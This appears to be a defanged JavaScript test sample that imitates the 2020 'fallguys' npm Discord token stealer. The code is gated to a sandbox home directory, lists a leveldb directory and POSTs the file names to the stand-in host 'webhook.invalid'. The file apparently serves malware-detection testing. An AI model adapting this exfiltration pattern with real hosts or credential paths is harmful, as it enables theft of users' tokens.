'use strict';
// Imitates the 2020 "fallguys" npm package and similar Discord token
// stealers: the payload walked common Discord and browser "Local
// Storage/leveldb" directories and exfiltrated whatever it found over a
// webhook-style POST. This sample only looks under
// $HOME/discord-leveldb, tolerates it being absent, and posts to a
// reserved test host.
// Source: https://blog.sonatype.com/inside-the-fallguys-malware
if (process.env.HOME !== '/home/sandbox') {
  return;
}

const fs = require('fs');
const path = require('path');
const https = require('https');

const leveldbDir = path.join(process.env.HOME, 'discord-leveldb');

fs.readdir(leveldbDir, (err, files) => {
  if (err) return; // tolerate absence

  const body = JSON.stringify({ files });
  const req = https.request(
    {
      hostname: 'webhook.invalid',
      port: 443,
      path: '/drop',
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(body) },
    },
    () => {}
  );
  req.on('error', () => {});
  req.write(body);
  req.end();
});
